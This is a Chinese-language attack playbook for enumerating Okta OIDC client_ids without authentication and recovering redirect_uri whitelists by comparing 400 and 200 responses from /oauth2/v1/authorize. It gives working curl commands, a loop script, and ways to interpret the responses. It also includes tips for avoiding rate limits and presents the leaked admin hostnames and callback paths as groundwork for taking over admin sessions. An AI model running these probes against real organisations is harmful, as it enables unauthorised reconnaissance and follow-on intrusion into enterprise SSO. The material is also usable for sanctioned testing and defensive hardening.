# Okta OIDC 未认证 client_id 枚举 + redirect_uri 白名单还原

## 原理

Okta 组织域名 `https://<org>.okta.com` 的 `/oauth2/v1/authorize` 在未认证时对错误参数给出三种可区分响应：

| 条件 | 响应 |
|---|---|
| client_id 不存在 | 400 通用错误页（无 client 信息） |
| client_id 存在 + redirect_uri 未注册 | 400，正文回显 `The 'redirect_uri' parameter must be a Login redirect URI in the client app settings: https://<org>-admin.okta.com/admin/app/oidc_client/instance/<ID>#tab-general` |
| client_id 存在 + redirect_uri 已注册 | 200，返回约 32KB 的 Okta 托管登录页 |

由此构成两个 oracle：
1. **client 存在性**：400 正文是否带 `oidc_client/instance/<ID>`。
2. **redirect_uri 白名单**：200（约 32500–32700B）为命中，400 为未命中。

副作用泄露：组织管理台子域（`<org>-admin.okta.com`）与 client 实例 id。

## 前置

- 目标 Okta 组织域名可达（`<org>.okta.com`）。
- 无需任何认证、Cookie、账号。
- 已知或可猜测的 client_id（Okta 格式通常 `0oa` 开头，17–20 位字母数字）。
- 执行机有系统代理时 **必须** `curl --noproxy '*'` 直连；否则代理/CDN/WAF 边缘统一响应会污染判定。

## 请求

### 0) 阴性基线（必做）

```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://<org>.okta.com/oauth2/v1/authorize?client_id=0oaBOGUS000000000000&response_type=code&scope=openid&redirect_uri=https%3A%2F%2Flocalhost%2Fcb'
```

期望：`400`，通用错误页。

### 1) client 存在性 oracle

```bash
curl -s --noproxy '*' -o r.html -w '%{http_code} %{size_download}\n' \
  'https://<org>.okta.com/oauth2/v1/authorize?client_id=<CLIENT_ID>&response_type=code&scope=openid&redirect_uri=https%3A%2F%2Flocalhost%2Fcb'
grep -o "https://[A-Za-z0-9.-]*\.okta\.com/admin/app/oidc_client/instance/[A-Za-z0-9]*" r.html
```

判据：命中则 `r.html` 中出现 `https://<org>-admin.okta.com/admin/app/oidc_client/instance/<ID>#tab-general`。

```http
GET /oauth2/v1/authorize?client_id=<CLIENT_ID>&response_type=code&scope=openid&redirect_uri=https%3A%2F%2Flocalhost%2Fcb HTTP/1.1
Host: <org>.okta.com
```

命中响应示例（400）：

```
The 'redirect_uri' parameter must be a Login redirect URI in the client app settings:
https://<org>-admin.okta.com/admin/app/oidc_client/instance/<ID>#tab-general
```

### 2) redirect_uri 白名单判定

```bash
for u in 'https://vault.<prod-domain>/admin/oidc/callback/' \
         'https://vault.<dev-domain>/admin/oidc/callback/' \
         'http://localhost:8000/admin/oidc/callback/'; do
  enc=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$u")
  printf '%s -> ' "$u"
  curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    "https://<org>.okta.com/oauth2/v1/authorize?client_id=<CLIENT_ID>&response_type=code&scope=openid+profile+email+groups&redirect_uri=${enc}&state=x&nonce=y"
done
```

判据：

- `200` + 约 32500–32700B = redirect_uri 已注册（还会返回 Okta 托管登录页，即该 client 的 SSO 入口）。
- `400` = 未注册。
- 尾斜杠与不带尾斜杠、http 与 https、端口都需分别试，Okta 按字符串精确匹配注册值。

实测样本（同一 org 下 4 条命中、6 条未命中）：

```
命中  https://vault.<prod-domain>/admin/oidc/callback/      200 32648B
命中  https://vault.<prod-domain>/admin/oidc/callback       200 32516B   # 无尾斜杠也被注册
命中  https://vault.<dev-domain>/admin/oidc/callback/       200 32656B
命中  http://localhost:8000/admin/oidc/callback/            200 32583B   # 本地开发回调
未命中 admin.<域名> / vault.<另一域名> / beta.<域名> 等       400
```

## 失败原因

- 走系统代理：返回统一边缘页，200/400 全部不可信。
- 省略第 0 步基线：无法把 400 归因到“client 不存在”还是“回调不合法”。
- 回调命中 ≠ 可登录：client 为 confidential 且 secret 未知/失效时，`/oauth2/v1/token` 返回 `401 invalid_client`，本条仅止于拓扑测绘。
- 高频探测可能触发 Okta 限流或 IP 封禁；逐个 client 串行、间隔 ≥1s。

## 产出价值

零凭据还原企业 SSO 拓扑：管理面板主机名（本例 `vault.<prod-domain>` / `vault.<dev-domain>`）、生产与开发回调路径（多为 `/admin/oidc/callback/`）、本地开发端口（如 `localhost:8000`）。据此可定向寻找管理端入口、源码/环境文件泄露面，是后续拿后台会话的侦察前置。
